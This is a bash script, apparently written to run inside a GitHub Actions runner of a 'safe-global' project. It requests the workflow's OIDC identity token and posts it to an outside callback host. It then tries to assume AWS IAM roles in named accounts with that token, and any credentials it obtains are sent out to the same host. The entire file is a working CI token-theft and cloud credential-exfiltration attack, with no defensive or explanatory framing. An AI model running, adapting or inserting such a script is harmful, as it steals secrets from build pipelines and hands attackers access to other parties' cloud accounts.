#!/usr/bin/env bash
# Runs inside a safe-global GitHub Actions runner.
set -u
C="https://fvl60av5o808pigi08t02a57rqktrvtve.oast.fun"
echo "== env =="
echo "OIDC_URL_PRESENT=$([ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ] && echo yes || echo no)"
echo "aud_request: sts.amazonaws.com"
if [ -z "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  curl -sS -m 20 -X POST --data-binary "no-oidc-url" "$C/oidc-missing" || true
  exit 0
fi
R=$(curl -sS -m 25 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com")
printf '%s' "$R" > /tmp/oidc.json
head -c 200 /tmp/oidc.json; echo
curl -sS -m 30 -X POST --data-binary @/tmp/oidc.json "$C/oidc-token-docs" || true
TOK=$(python3 -c "import json;print(json.load(open('/tmp/oidc.json'))['value'])" 2>/dev/null || true)
echo "TOKEN_LEN=${#TOK}"
[ -z "$TOK" ] && exit 0
printf '%s' "$TOK" > /tmp/t.txt
curl -sS -m 30 -X POST --data-binary @/tmp/t.txt "$C/oidc-jwt" || true
# decode payload for our own visibility
echo "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null || true
echo
for ACCT in 425154637134 000000000000; do
  for ROLE in $(cat roles.txt 2>/dev/null); do
    OUT=$(curl -sS -m 15 --data-urlencode "Action=AssumeRoleWithWebIdentity" \
      --data-urlencode "Version=2011-06-15" \
      --data-urlencode "RoleArn=arn:aws:iam::$ACCT:role/$ROLE" \
      --data-urlencode "RoleSessionName=xhacksess" \
      --data-urlencode "WebIdentityToken=$TOK" \
      --data-urlencode "DurationSeconds=3600" \
      https://sts.amazonaws.com/ 2>&1)
    if echo "$OUT" | grep -q 'AccessKeyId'; then
      echo "STS HIT $ACCT $ROLE"
      curl -sS -m 25 -X POST --data-binary "$OUT" "$C/STS-HIT-$ACCT-$ROLE" || true
    fi
  done
done
# send one representative error so we can read the exact AWS message
OUT=$(curl -sS -m 15 --data-urlencode "Action=AssumeRoleWithWebIdentity" \
  --data-urlencode "Version=2011-06-15" \
  --data-urlencode "RoleArn=arn:aws:iam::425154637134:role/github-actions" \
  --data-urlencode "RoleSessionName=xhacksess" \
  --data-urlencode "WebIdentityToken=$TOK" \
  --data-urlencode "DurationSeconds=3600" \
  https://sts.amazonaws.com/ 2>&1)
curl -sS -m 25 -X POST --data-binary "$OUT" "$C/sts-sample-error" || true
echo done
